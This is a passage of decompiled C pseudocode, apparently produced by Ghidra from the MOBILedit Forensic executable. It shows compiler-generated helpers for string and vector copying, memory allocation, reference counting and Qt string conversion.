            puVar12 = (ulonglong *)*puVar14;
          }
          if (puVar14[2] < (ulonglong)puVar11[2]) {
            bVar18 = false;
          }
          else {
            iVar7 = memcmp(puVar12,puVar15,puVar11[2]);
            bVar18 = iVar7 == 0;
          }
          if (0xf < local_e0) {
            pppppuVar16 = (undefined8 *****)local_f8;
            if ((0xfff < local_e0 + 1) &&
               (pppppuVar16 = (undefined8 *****)local_f8[-1],
               0x1f < (ulonglong)((longlong)local_f8 + (-8 - (longlong)pppppuVar16)))) {
                    // WARNING: Subroutine does not return
              _invalid_parameter_noinfo_noreturn();
            }
            thunk_FUN_140e3676c(pppppuVar16);
          }
          if (bVar18) {
            ppvVar10 = (void **)FUN_14041bb10(param_1,&local_f8,puVar14 + 4,param_4);
            if (&local_80 != ppvVar10) {
              if ((void *)0xf < local_c8) {
                pvVar13 = local_80;
                if ((0xfff < (longlong)local_c8 + 1U) &&
                   (pvVar13 = *(void **)((longlong)local_80 + -8),
                   0x1f < (ulonglong)((longlong)local_80 + (-8 - (longlong)pvVar13))))
                goto LAB_14041b9e4;
                thunk_FUN_140e3676c(pvVar13);
              }
              local_80 = *ppvVar10;
              pvStack_78 = ppvVar10[1];
              local_70 = ppvVar10[2];
              local_c8 = ppvVar10[3];
              ppvVar10[2] = (void *)0x0;
              ppvVar10[3] = (void *)0xf;
              *(undefined1 *)ppvVar10 = 0;
              pvStack_68 = local_c8;
            }
            if (0xf < local_e0) {
              pppppuVar16 = (undefined8 *****)local_f8;
              if ((0xfff < local_e0 + 1) &&
                 (pppppuVar16 = (undefined8 *****)local_f8[-1],
                 0x1f < (ulonglong)((longlong)local_f8 + (-8 - (longlong)pppppuVar16)))) {
LAB_14041b9e4:
                    // WARNING: Subroutine does not return
                _invalid_parameter_noinfo_noreturn();
              }
              thunk_FUN_140e3676c(pppppuVar16);
            }
          }
        }
      }
    }
    puVar14 = puVar14 + 8;
    pvVar13 = local_b0;
    pvVar4 = local_90;
  } while( true );
}


/* [VA: 0x14041bb10 | MOBILeditForensic.exe.c:674868] */
undefined8 FUN_14041bb10(longlong *param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  int *piVar1;
  int iVar2;
  undefined8 uVar3;
  longlong *plVar4;
  longlong lVar5;
  QString *pQVar6;
  QListData *pQVar7;
  QHashData *pQVar8;
  longlong *plVar9;
  QByteArray *this;
  undefined8 local_res10;
  longlong local_90;
  longlong lStack_88;
  undefined8 local_80;
  longlong *local_78;
  longlong local_70;
  undefined4 local_68;
  undefined8 local_60;
  longlong *plStack_58;
  longlong local_50;
  undefined4 local_48;
  undefined8 local_40;
  longlong *local_38;
  
  local_res10 = param_2;
  pQVar6 = (QString *)QString::fromStdString((basic_string<> *)&local_res10);
  pQVar7 = (QListData *)FUN_14059d840(&local_90,pQVar6);
  pQVar8 = FUN_14041af70(param_1,0,pQVar7);
  local_70 = *(longlong *)pQVar8;
  local_68 = *(undefined4 *)(pQVar8 + 8);
  if (*(longlong *)(pQVar8 + 0x18) != 0) {
    LOCK();
    piVar1 = (int *)(*(longlong *)(pQVar8 + 0x18) + 8);
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  uVar3 = *(undefined8 *)(pQVar8 + 0x10);
  plVar4 = *(longlong **)(pQVar8 + 0x18);
  local_50 = local_70;
  local_48 = local_68;
  local_40 = uVar3;
  local_38 = plVar4;
  QString::~QString((QString *)&lStack_88);
  FUN_14010aaa0(&local_90);
  QString::~QString((QString *)&local_res10);
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    *(int *)(plVar4 + 1) = (int)plVar4[1] + 1;
    UNLOCK();
  }
  local_60 = uVar3;
  plStack_58 = plVar4;
  plVar9 = FUN_140418d70((longlong)param_1,&local_80);
  local_90 = *plVar9;
  lStack_88 = plVar9[1];
  *plVar9 = 0;
  plVar9[1] = 0;
  this = FUN_140beb000((QByteArray *)&local_res10,&local_90,&local_70,param_4);
  QByteArray::toStdString(this);
  QByteArray::~QByteArray((QByteArray *)&local_res10);
  if (local_78 != (longlong *)0x0) {
    LOCK();
    plVar9 = local_78 + 1;
    lVar5 = *plVar9;
    *(int *)plVar9 = (int)*plVar9 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*local_78)(local_78);
      LOCK();
      piVar1 = (int *)((longlong)local_78 + 0xc);
      iVar2 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar2 == 1) {
        (**(code **)(*local_78 + 8))(local_78);
      }
    }
  }
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar9 = plVar4 + 1;
    lVar5 = *plVar9;
    *(int *)plVar9 = (int)*plVar9 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*plVar4)(plVar4);
      LOCK();
      piVar1 = (int *)((longlong)plVar4 + 0xc);
      iVar2 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar2 == 1) {
        (**(code **)(*plVar4 + 8))(plVar4);
      }
    }
  }
  return param_2;
}


/* [VA: 0x14041bcb0 | MOBILeditForensic.exe.c:674972] */
char * FUN_14041bcb0(void)

{
  return "Bad any_cast";
}


/* [VA: 0x14041bd60 | MOBILeditForensic.exe.c:674980] */
undefined8 * FUN_14041bd60(undefined8 *param_1,undefined8 param_2,undefined8 *param_3)

{
  FUN_140293c50(param_1,param_3);
  return param_1;
}


/* [VA: 0x14041bd80 | MOBILeditForensic.exe.c:674989] */
undefined8 * FUN_14041bd80(undefined8 *param_1,undefined8 param_2,longlong *param_3)

{
  longlong lVar1;
  ulonglong uVar2;
  size_t _Size;
  void *_Dst;
  
  *param_1 = 0;
  param_1[1] = 0;
  param_1[2] = 0;
  uVar2 = param_3[1] - *param_3;
  if (uVar2 != 0) {
    if (0x7fffffffffffffff < uVar2) {
                    // WARNING: Subroutine does not return
      FUN_1400e35b0();
    }
    if (uVar2 < 0x1000) {
      _Dst = (void *)FUN_140e361a4(uVar2);
    }
    else {
      if (uVar2 + 0x27 <= uVar2) {
                    // WARNING: Subroutine does not return
        FUN_1400eab20();
      }
      lVar1 = FUN_140e361a4(uVar2 + 0x27);
      if (lVar1 == 0) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      _Dst = (void *)(lVar1 + 0x27U & 0xffffffffffffffe0);
      *(longlong *)((longlong)_Dst - 8) = lVar1;
    }
    *param_1 = _Dst;
    param_1[1] = _Dst;
    param_1[2] = (longlong)_Dst + uVar2;
    _Size = param_3[1] - *param_3;
    memmove(_Dst,(void *)*param_3,_Size);
    param_1[1] = _Size + (longlong)_Dst;
  }
  return param_1;
}


/* [VA: 0x14041be70 | MOBILeditForensic.exe.c:675034] */
undefined8 * FUN_14041be70(undefined8 *param_1,undefined8 param_2,undefined8 *param_3)

{
  FUN_140293c50(param_1,param_3);
  return param_1;
}


/* [VA: 0x14041be90 | MOBILeditForensic.exe.c:675043] */
undefined8 * FUN_14041be90(undefined8 *param_1,undefined8 param_2,longlong *param_3)

{
  longlong lVar1;
  ulonglong uVar2;
  size_t _Size;
  void *_Dst;
  
  *param_1 = 0;
  param_1[1] = 0;
  param_1[2] = 0;
  uVar2 = param_3[1] - *param_3;
  if (uVar2 != 0) {
    if (0x7fffffffffffffff < uVar2) {
                    // WARNING: Subroutine does not return
      FUN_1400e35b0();
    }
    if (uVar2 < 0x1000) {
      _Dst = (void *)FUN_140e361a4(uVar2);
    }
    else {
      if (uVar2 + 0x27 <= uVar2) {
                    // WARNING: Subroutine does not return
        FUN_1400eab20();
      }
      lVar1 = FUN_140e361a4(uVar2 + 0x27);
      if (lVar1 == 0) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      _Dst = (void *)(lVar1 + 0x27U & 0xffffffffffffffe0);
      *(longlong *)((longlong)_Dst - 8) = lVar1;
    }
    *param_1 = _Dst;
    param_1[1] = _Dst;
    param_1[2] = (longlong)_Dst + uVar2;
    _Size = param_3[1] - *param_3;
    memmove(_Dst,(void *)*param_3,_Size);
    param_1[1] = _Size + (longlong)_Dst;
  }
  return param_1;
}


/* [VA: 0x14041bf80 | MOBILeditForensic.exe.c:675088] */
undefined8 * FUN_14041bf80(undefined8 *param_1,undefined8 param_2,longlong *param_3)

{
  longlong lVar1;
  ulonglong uVar2;
  size_t _Size;
  void *_Dst;
  
  *param_1 = 0;
  param_1[1] = 0;
  param_1[2] = 0;
  uVar2 = param_3[1] - *param_3;
  if (uVar2 != 0) {
    if (0x7fffffffffffffff < uVar2) {
                    // WARNING: Subroutine does not return
      FUN_1400e35b0();
    }
    if (uVar2 < 0x1000) {
      _Dst = (void *)FUN_140e361a4(uVar2);
    }
    else {
      if (uVar2 + 0x27 <= uVar2) {
                    // WARNING: Subroutine does not return
        FUN_1400eab20();
      }
      lVar1 = FUN_140e361a4(uVar2 + 0x27);
      if (lVar1 == 0) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      _Dst = (void *)(lVar1 + 0x27U & 0xffffffffffffffe0);
      *(longlong *)((longlong)_Dst - 8) = lVar1;
    }
    *param_1 = _Dst;
    param_1[1] = _Dst;
    param_1[2] = (longlong)_Dst + uVar2;
    _Size = param_3[1] - *param_3;
    memmove(_Dst,(void *)*param_3,_Size);
    param_1[1] = _Size + (longlong)_Dst;
  }
  return param_1;
}


/* [VA: 0x14041c130 | MOBILeditForensic.exe.c:675133] */
undefined8 *
FUN_14041c130(undefined8 *param_1,undefined8 param_2,undefined8 param_3,undefined4 *param_4)

{
  longlong lVar1;
  
  *param_1 = param_2;
  param_1[1] = 0;
  lVar1 = FUN_140e361a4(0x58);
  param_1[1] = lVar1;
  *(undefined4 *)(lVar1 + 0x20) = *param_4;
  *(undefined4 *)(lVar1 + 0x28) = param_4[2];
  *(undefined8 *)(lVar1 + 0x30) = *(undefined8 *)(param_4 + 4);
  FUN_140293c50((undefined8 *)(lVar1 + 0x38),(undefined8 *)(param_4 + 6));
  *(undefined8 *)param_1[1] = param_3;
  *(undefined8 *)(param_1[1] + 8) = param_3;
  *(undefined8 *)(param_1[1] + 0x10) = param_3;
  *(undefined1 *)(param_1[1] + 0x18) = 0;
  *(undefined1 *)(param_1[1] + 0x19) = 0;
  return param_1;
}


/* [VA: 0x14041c1d0 | MOBILeditForensic.exe.c:675157] */
undefined8 * FUN_14041c1d0(undefined8 *param_1,undefined8 *param_2)

{
  int *piVar1;
  undefined8 local_18;
  undefined8 uStack_10;
  
  *(undefined4 *)(param_1 + 1) = 1;
  *param_1 = std::_Ref_count_obj2<>::vftable;
  *(undefined4 *)((longlong)param_1 + 0xc) = 1;
  if (param_2[1] != 0) {
    LOCK();
    piVar1 = (int *)(param_2[1] + 8);
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  local_18 = *param_2;
  uStack_10 = param_2[1];
  FUN_140435b60(param_1 + 2,&local_18);
  return param_1;
}


/* [VA: 0x14041c250 | MOBILeditForensic.exe.c:675181] */
undefined4 * FUN_14041c250(undefined4 *param_1,undefined4 *param_2,undefined4 *param_3)

{
  *param_1 = *param_2;
  param_1[2] = *param_3;
  *(undefined8 *)(param_1 + 4) = *(undefined8 *)(param_3 + 2);
  FUN_140293c50((undefined8 *)(param_1 + 6),(undefined8 *)(param_3 + 4));
  return param_1;
}


/* [VA: 0x14041c310 | MOBILeditForensic.exe.c:675193] */
undefined4 * FUN_14041c310(undefined4 *param_1,undefined8 param_2,undefined8 *param_3)

{
  undefined4 *puVar1;
  
  puVar1 = (undefined4 *)*param_3;
  *param_1 = *puVar1;
  *(undefined8 *)(param_1 + 2) = *(undefined8 *)(puVar1 + 2);
  FUN_140293c50((undefined8 *)(param_1 + 4),(undefined8 *)(puVar1 + 4));
  *(undefined8 *)(param_1 + 0xc) = 0;
  *(undefined8 *)(param_1 + 0xe) = 0;
  *(undefined8 *)(param_1 + 0x10) = 0;
  return param_1;
}


/* [VA: 0x14041c370 | MOBILeditForensic.exe.c:675210] */
undefined4 * FUN_14041c370(undefined4 *param_1,undefined4 *param_2,longlong *param_3)

{
  ulonglong *puVar1;
  ulonglong uVar2;
  undefined4 *puVar3;
  
  *param_1 = *param_2;
  *(undefined8 *)(param_1 + 2) = *(undefined8 *)(param_2 + 2);
  FUN_140293c50((undefined8 *)(param_1 + 4),(undefined8 *)(param_2 + 4));
  puVar1 = (ulonglong *)(param_1 + 0xc);
  *puVar1 = 0;
  *(undefined8 *)(param_1 + 0xe) = 0;
  *(undefined8 *)(param_1 + 0x10) = 0;
  uVar2 = (param_3[1] - *param_3) / 0x60;
  if (uVar2 != 0) {
    if (0x2aaaaaaaaaaaaaa < uVar2) {
                    // WARNING: Subroutine does not return
      FUN_14043e8a0();
    }
    FUN_14043aa20(puVar1,uVar2);
    puVar3 = FUN_14042a1d0((undefined1 *)*param_3,(undefined1 *)param_3[1],(undefined4 *)*puVar1,
                           puVar1);
    *(undefined4 **)(param_1 + 0xe) = puVar3;
  }
  return param_1;
}


/* [VA: 0x14041c430 | MOBILeditForensic.exe.c:675240] */
undefined8 *
FUN_14041c430(undefined8 *param_1,undefined8 param_2,undefined8 param_3,undefined4 *param_4,
             longlong *param_5)

{
  ulonglong uVar1;
  longlong lVar2;
  undefined4 *puVar3;
  ulonglong *puVar4;
  
  *param_1 = param_2;
  param_1[1] = 0;
  lVar2 = FUN_140e361a4(0x68);
  param_1[1] = lVar2;
  *(undefined4 *)(lVar2 + 0x20) = *param_4;
  *(undefined8 *)(lVar2 + 0x28) = *(undefined8 *)(param_4 + 2);
  FUN_140293c50((undefined8 *)(lVar2 + 0x30),(undefined8 *)(param_4 + 4));
  puVar4 = (ulonglong *)(lVar2 + 0x50);
  *puVar4 = 0;
  *(undefined8 *)(lVar2 + 0x58) = 0;
  *(undefined8 *)(lVar2 + 0x60) = 0;
  uVar1 = (param_5[1] - *param_5) / 0x60;
  if (uVar1 != 0) {
    if (0x2aaaaaaaaaaaaaa < uVar1) {
                    // WARNING: Subroutine does not return
      FUN_14043e8a0();
    }
    FUN_14043aa20(puVar4,uVar1);
    puVar3 = FUN_14042a1d0((undefined1 *)*param_5,(undefined1 *)param_5[1],(undefined4 *)*puVar4,
                           puVar4);
    *(undefined4 **)(lVar2 + 0x58) = puVar3;
  }
  *(undefined8 *)param_1[1] = param_3;
  *(undefined8 *)(param_1[1] + 8) = param_3;
  *(undefined8 *)(param_1[1] + 0x10) = param_3;
  *(undefined1 *)(param_1[1] + 0x18) = 0;
  *(undefined1 *)(param_1[1] + 0x19) = 0;
  return param_1;
}


/* [VA: 0x14041c550 | MOBILeditForensic.exe.c:675282] */
undefined8 *
FUN_14041c550(undefined8 *param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,
             undefined8 *param_5)

{
  undefined4 *puVar1;
  longlong lVar2;
  
  *param_1 = param_2;
  param_1[1] = 0;
  lVar2 = FUN_140e361a4(0x68);
  param_1[1] = lVar2;
  puVar1 = (undefined4 *)*param_5;
  *(undefined4 *)(lVar2 + 0x20) = *puVar1;
  *(undefined8 *)(lVar2 + 0x28) = *(undefined8 *)(puVar1 + 2);
  FUN_140293c50((undefined8 *)(lVar2 + 0x30),(undefined8 *)(puVar1 + 4));
  *(undefined8 *)(lVar2 + 0x50) = 0;
  *(undefined8 *)(lVar2 + 0x58) = 0;
  *(undefined8 *)(lVar2 + 0x60) = 0;
  *(undefined8 *)param_1[1] = param_3;
  *(undefined8 *)(param_1[1] + 8) = param_3;
  *(undefined8 *)(param_1[1] + 0x10) = param_3;
  *(undefined1 *)(param_1[1] + 0x18) = 0;
  *(undefined1 *)(param_1[1] + 0x19) = 0;
  return param_1;
}


/* [VA: 0x14041c760 | MOBILeditForensic.exe.c:675311] */
undefined8 * FUN_14041c760(undefined8 *param_1,undefined8 param_2,undefined8 *param_3)

{
  FUN_140293c50(param_1,param_3);
  return param_1;
}


/* [VA: 0x14041c780 | MOBILeditForensic.exe.c:675320] */
undefined8 * FUN_14041c780(undefined8 *param_1,undefined8 param_2,longlong *param_3)

{
  longlong lVar1;
  ulonglong uVar2;
  size_t _Size;
  void *_Dst;
  
  *param_1 = 0;
  param_1[1] = 0;
  param_1[2] = 0;
  uVar2 = param_3[1] - *param_3;
  if (uVar2 != 0) {
    if (0x7fffffffffffffff < uVar2) {
                    // WARNING: Subroutine does not return
      FUN_1400e35b0();
    }
    if (uVar2 < 0x1000) {
      _Dst = (void *)FUN_140e361a4(uVar2);
    }
    else {
      if (uVar2 + 0x27 <= uVar2) {
                    // WARNING: Subroutine does not return
        FUN_1400eab20();
      }
      lVar1 = FUN_140e361a4(uVar2 + 0x27);
      if (lVar1 == 0) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      _Dst = (void *)(lVar1 + 0x27U & 0xffffffffffffffe0);
      *(longlong *)((longlong)_Dst - 8) = lVar1;
    }
    *param_1 = _Dst;
    param_1[1] = _Dst;
    param_1[2] = (longlong)_Dst + uVar2;
    _Size = param_3[1] - *param_3;
    memmove(_Dst,(void *)*param_3,_Size);
    param_1[1] = _Size + (longlong)_Dst;
  }
  return param_1;
}


/* [VA: 0x14041c8a0 | MOBILeditForensic.exe.c:675365] */
undefined8 * FUN_14041c8a0(undefined8 *param_1,void *param_2,void *param_3)

{
  undefined1 *puVar1;
  ulonglong uVar2;
  undefined1 *puVar3;
  longlong lVar4;
  void *_Dst;
  ulonglong _Size;
  
  _Dst = (void *)0x0;
  *param_1 = 0;
  param_1[1] = 0;
  param_1[2] = 0;
  param_1[3] = 0;
  if (param_2 == param_3) {
    param_1[3] = 0xf;
    *(undefined1 *)param_1 = 0;
    return param_1;
  }
  _Size = (longlong)param_3 - (longlong)param_2;
  if (0x7fffffffffffffff < _Size) {
                    // WARNING: Subroutine does not return
    FUN_1400e7ad0();
  }
  if (_Size < 0x10) {
    param_1[2] = _Size;
    param_1[3] = 0xf;
    memcpy(param_1,param_2,_Size);
    *(undefined1 *)(_Size + (longlong)param_1) = 0;
    return param_1;
  }
  uVar2 = _Size | 0xf;
  if (uVar2 < 0x8000000000000000) {
    if (uVar2 < 0x16) {
      uVar2 = 0x16;
    }
    puVar1 = (undefined1 *)(uVar2 + 1);
    if (puVar1 == (undefined1 *)0x0) goto LAB_14041c991;
    if (puVar1 < (undefined1 *)0x1000) {
      _Dst = (void *)FUN_140e361a4((size_t)puVar1);
      goto LAB_14041c991;
    }
    puVar3 = (undefined1 *)(uVar2 + 0x28);
    if (puVar3 <= puVar1) {
                    // WARNING: Subroutine does not return
      FUN_1400eab20();
    }
  }
  else {
    puVar3 = &DAT_8000000000000027;
    uVar2 = 0x7fffffffffffffff;
  }
  lVar4 = FUN_140e361a4((size_t)puVar3);
  if (lVar4 == 0) {
                    // WARNING: Subroutine does not return
    _invalid_parameter_noinfo_noreturn();
  }
  _Dst = (void *)(lVar4 + 0x27U & 0xffffffffffffffe0);
  *(longlong *)((longlong)_Dst - 8) = lVar4;
LAB_14041c991:
  *param_1 = _Dst;
  param_1[2] = _Size;
  param_1[3] = uVar2;
  memcpy(_Dst,param_2,_Size);
  *(undefined1 *)((longlong)_Dst + _Size) = 0;
  return param_1;
}


/* [VA: 0x14041cdf0 | MOBILeditForensic.exe.c:675436] */
ulonglong * FUN_14041cdf0(ulonglong *param_1,void *param_2,void *param_3)

{
  undefined1 *puVar1;
  undefined1 *puVar2;
  longlong lVar3;
  ulonglong uVar4;
  ulonglong _Size;
  ulonglong uVar5;
  ulonglong *_Dst;
  
  uVar4 = 0;
  uVar5 = 0xf;
  *param_1 = 0;
  param_1[1] = 0;
  param_1[2] = 0;
  param_1[3] = 0xf;
  if (param_2 == param_3) {
    *(undefined1 *)param_1 = 0;
    return param_1;
  }
  _Size = (longlong)param_3 - (longlong)param_2;
  if (0x7fffffffffffffff < _Size) {
                    // WARNING: Subroutine does not return
    FUN_1400e7ad0();
  }
  if (_Size < 0x10) goto LAB_14041cec0;
  uVar5 = _Size | 0xf;
  if (uVar5 < 0x8000000000000000) {
    if (uVar5 < 0x16) {
      uVar5 = 0x16;
    }
    puVar1 = (undefined1 *)(uVar5 + 1);
    if (puVar1 != (undefined1 *)0x0) {
      if ((undefined1 *)0xfff < puVar1) {
        puVar2 = (undefined1 *)(uVar5 + 0x28);
        if (puVar2 <= puVar1) {
                    // WARNING: Subroutine does not return
          FUN_1400eab20();
        }
        goto LAB_14041ce66;
      }
      uVar4 = FUN_140e361a4((size_t)puVar1);
    }
  }
  else {
    uVar5 = 0x7fffffffffffffff;
    puVar2 = &DAT_8000000000000027;
LAB_14041ce66:
    lVar3 = FUN_140e361a4((size_t)puVar2);
    if (lVar3 == 0) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    uVar4 = lVar3 + 0x27U & 0xffffffffffffffe0;
    *(longlong *)(uVar4 - 8) = lVar3;
  }
  *param_1 = uVar4;
  param_1[3] = uVar5;
LAB_14041cec0:
  _Dst = param_1;
  if (0xf < uVar5) {
    _Dst = (ulonglong *)*param_1;
  }
  memmove(_Dst,param_2,_Size);
  param_1[2] = _Size;
  *(undefined1 *)((longlong)_Dst + _Size) = 0;
  return param_1;
}


/* [VA: 0x14041cf70 | MOBILeditForensic.exe.c:675508] */
longlong * FUN_14041cf70(longlong *param_1,longlong *param_2,undefined8 param_3,undefined8 param_4)

{
  char cVar1;
  longlong *plVar2;
  longlong *plVar3;
  longlong lVar4;
  longlong *plVar5;
  longlong lVar6;
  undefined8 *puVar7;
  
  *param_1 = 0;
  param_1[1] = 0;
  lVar6 = FUN_140e361a4(0x68);
  *(longlong *)lVar6 = lVar6;
  *(longlong *)(lVar6 + 8) = lVar6;
  *(longlong *)(lVar6 + 0x10) = lVar6;
  *(undefined2 *)(lVar6 + 0x18) = 0x101;
  *param_1 = lVar6;
  puVar7 = FUN_140420610(param_1,*(undefined8 **)(*param_2 + 8),lVar6,param_4);
  *(undefined8 **)(*param_1 + 8) = puVar7;
  param_1[1] = param_2[1];
  plVar2 = (longlong *)*param_1;
  plVar3 = (longlong *)plVar2[1];
  if (*(char *)((longlong)plVar3 + 0x19) == '\0') {
    cVar1 = *(char *)(*plVar3 + 0x19);
    plVar5 = (longlong *)*plVar3;
    while (cVar1 == '\0') {
      cVar1 = *(char *)(*plVar5 + 0x19);
      plVar3 = plVar5;
      plVar5 = (longlong *)*plVar5;
    }
    *plVar2 = (longlong)plVar3;
    lVar6 = *(longlong *)(*param_1 + 8);
    lVar4 = *(longlong *)(lVar6 + 0x10);
    cVar1 = *(char *)(lVar4 + 0x19);
    while (cVar1 == '\0') {
      cVar1 = *(char *)(*(longlong *)(lVar4 + 0x10) + 0x19);
      lVar6 = lVar4;
      lVar4 = *(longlong *)(lVar4 + 0x10);
    }
    *(longlong *)(*param_1 + 0x10) = lVar6;
  }
  else {
    *plVar2 = (longlong)plVar2;
    *(longlong *)(*param_1 + 0x10) = *param_1;
  }
  return param_1;
}


/* [VA: 0x14041d050 | MOBILeditForensic.exe.c:675560] */
longlong * FUN_14041d050(longlong *param_1,longlong *param_2,undefined8 param_3,undefined8 param_4)

{
  longlong lVar1;
  
  *param_1 = 0;
  param_1[1] = 0;
  lVar1 = FUN_140e361a4(0x58);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  *param_1 = lVar1;
  FUN_140420320(param_1,param_2,param_3,param_4);
  return param_1;
}


/* [VA: 0x14041d0d0 | MOBILeditForensic.exe.c:675579] */
undefined4 * FUN_14041d0d0(undefined4 *param_1,undefined8 *param_2)

{
  undefined4 *puVar1;
  
  puVar1 = (undefined4 *)*param_2;
  *param_1 = *puVar1;
  *(undefined8 *)(param_1 + 2) = *(undefined8 *)(puVar1 + 2);
  FUN_140293c50((undefined8 *)(param_1 + 4),(undefined8 *)(puVar1 + 4));
  *(undefined8 *)(param_1 + 0xc) = 0;
  *(undefined8 *)(param_1 + 0xe) = 0;
  *(undefined8 *)(param_1 + 0x10) = 0;
  return param_1;
}


/* [VA: 0x14041d170 | MOBILeditForensic.exe.c:675596] */
undefined4 * FUN_14041d170(undefined4 *param_1,undefined4 *param_2,void *param_3)

{
  size_t sVar1;
  
  *param_1 = *param_2;
  sVar1 = 0xffffffffffffffff;
  *(undefined8 *)(param_1 + 2) = 0;
  *(undefined8 *)(param_1 + 4) = 0;
  *(undefined8 *)(param_1 + 6) = 0;
  *(undefined8 *)(param_1 + 8) = 0;
  do {
    sVar1 = sVar1 + 1;
  } while (*(char *)((longlong)param_3 + sVar1) != '\0');
  FUN_1400ff800((undefined8 *)(param_1 + 2),param_3,sVar1);
  return param_1;
}


/* [VA: 0x14041d1c0 | MOBILeditForensic.exe.c:675616] */
undefined4 * FUN_14041d1c0(undefined4 *param_1,undefined4 *param_2,void *param_3)

{
  size_t sVar1;
  
  *param_1 = *param_2;
  sVar1 = 0xffffffffffffffff;
  *(undefined8 *)(param_1 + 2) = 0;
  *(undefined8 *)(param_1 + 4) = 0;
  *(undefined8 *)(param_1 + 6) = 0;
  *(undefined8 *)(param_1 + 8) = 0;
  do {
    sVar1 = sVar1 + 1;
  } while (*(char *)((longlong)param_3 + sVar1) != '\0');
  FUN_1400ff800((undefined8 *)(param_1 + 2),param_3,sVar1);
  return param_1;
}


/* [VA: 0x14041d210 | MOBILeditForensic.exe.c:675636] */
undefined4 * FUN_14041d210(undefined4 *param_1,undefined4 *param_2)

{
  *param_1 = *param_2;
  param_1[2] = param_2[2];
  *(undefined8 *)(param_1 + 4) = *(undefined8 *)(param_2 + 4);
  FUN_140293c50((undefined8 *)(param_1 + 6),(undefined8 *)(param_2 + 6));
  return param_1;
}


/* [VA: 0x14041d260 | MOBILeditForensic.exe.c:675648] */
longlong FUN_14041d260(undefined8 *param_1,void *param_2)

{
  size_t _Size;
  int iVar1;
  size_t sVar2;
  uint7 uVar3;
  undefined4 extraout_var;
  
  sVar2 = 0xffffffffffffffff;
  do {
    sVar2 = sVar2 + 1;
  } while (*(char *)((longlong)param_2 + sVar2) != '\0');
  _Size = param_1[2];
  if (0xf < (ulonglong)param_1[3]) {
    param_1 = (undefined8 *)*param_1;
  }
  uVar3 = (uint7)(sVar2 >> 8);
  if (_Size != sVar2) {
    return (ulonglong)uVar3 << 8;
  }
  if (_Size == 0) {
    return CONCAT71(uVar3,1);
  }
  iVar1 = memcmp(param_1,param_2,_Size);
  return CONCAT71((int7)(CONCAT44(extraout_var,iVar1) >> 8),iVar1 == 0);
}


/* [VA: 0x14041d2d0 | MOBILeditForensic.exe.c:675678] */
longlong * FUN_14041d2d0(longlong *param_1,longlong *param_2,undefined8 *param_3)

{
  size_t *psVar1;
  longlong lVar2;
  longlong *plVar3;
  
  psVar1 = param_3 + 2;
  if (0xf < (ulonglong)param_3[3]) {
    param_3 = (undefined8 *)*param_3;
  }
  plVar3 = FUN_1403137b0(param_2,param_3,*psVar1);
  *param_1 = 0;
  param_1[1] = 0;
  param_1[2] = 0;
  param_1[3] = 0;
  lVar2 = plVar3[1];
  *param_1 = *plVar3;
  param_1[1] = lVar2;
  lVar2 = plVar3[3];
  param_1[2] = plVar3[2];
  param_1[3] = lVar2;
  plVar3[2] = 0;
  plVar3[3] = 0xf;
  *(undefined1 *)plVar3 = 0;
  return param_1;
}


/* [VA: 0x14041d340 | MOBILeditForensic.exe.c:675708] */
longlong * FUN_14041d340(longlong *param_1,longlong *param_2,void *param_3)

{
  longlong lVar1;
  longlong *plVar2;
  size_t sVar3;
  
  sVar3 = 0xffffffffffffffff;
  do {
    sVar3 = sVar3 + 1;
  } while (*(char *)((longlong)param_3 + sVar3) != '\0');
  plVar2 = FUN_1403137b0(param_2,param_3,sVar3);
  *param_1 = 0;
  param_1[1] = 0;
  param_1[2] = 0;
  param_1[3] = 0;
  lVar1 = plVar2[1];
  *param_1 = *plVar2;
  param_1[1] = lVar1;
  lVar1 = plVar2[3];
  param_1[2] = plVar2[2];
  param_1[3] = lVar1;
  plVar2[2] = 0;
  plVar2[3] = 0xf;
  *(undefined1 *)plVar2 = 0;
  return param_1;
}


/* [VA: 0x14041d3b0 | MOBILeditForensic.exe.c:675738] */
undefined8 * FUN_14041d3b0(undefined8 *param_1,void *param_2,undefined8 *param_3)

{
  undefined8 *puVar1;
  ulonglong uVar2;
  byte local_res18;
  
  uVar2 = 0xffffffffffffffff;
  do {
    uVar2 = uVar2 + 1;
  } while (*(char *)((longlong)param_2 + uVar2) != '\0');
  if (uVar2 <= 0x7fffffffffffffff - param_3[2]) {
    puVar1 = param_3;
    if (0xf < (ulonglong)param_3[3]) {
      puVar1 = (undefined8 *)*param_3;
    }
    FUN_140434dc0(param_1,(ulonglong)local_res18,param_3,param_2,uVar2,puVar1,param_3[2]);
    return param_1;
  }
                    // WARNING: Subroutine does not return
  FUN_1400e7ad0();
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x14041d420 | MOBILeditForensic.exe.c:675765] */
undefined8 FUN_14041d420(undefined8 *param_1,undefined8 *param_2)

{
  longlong *plVar1;
  int iVar2;
  undefined8 *puVar3;
  undefined8 *puVar4;
  undefined8 ****ppppuVar5;
  bool bVar6;
  undefined8 uVar7;
  undefined1 auStackY_78 [32];
  byte local_38;
  undefined8 ***local_30 [2];
  ulonglong local_20;
  ulonglong local_18;
  ulonglong local_10;
  
  local_10 = DAT_143526600 ^ (ulonglong)auStackY_78;
  plVar1 = (longlong *)*param_1;
  bVar6 = false;
  puVar4 = param_2;
  if (0xf < (ulonglong)param_2[3]) {
    puVar4 = (undefined8 *)*param_2;
  }
  if (param_2[2] == 6) {
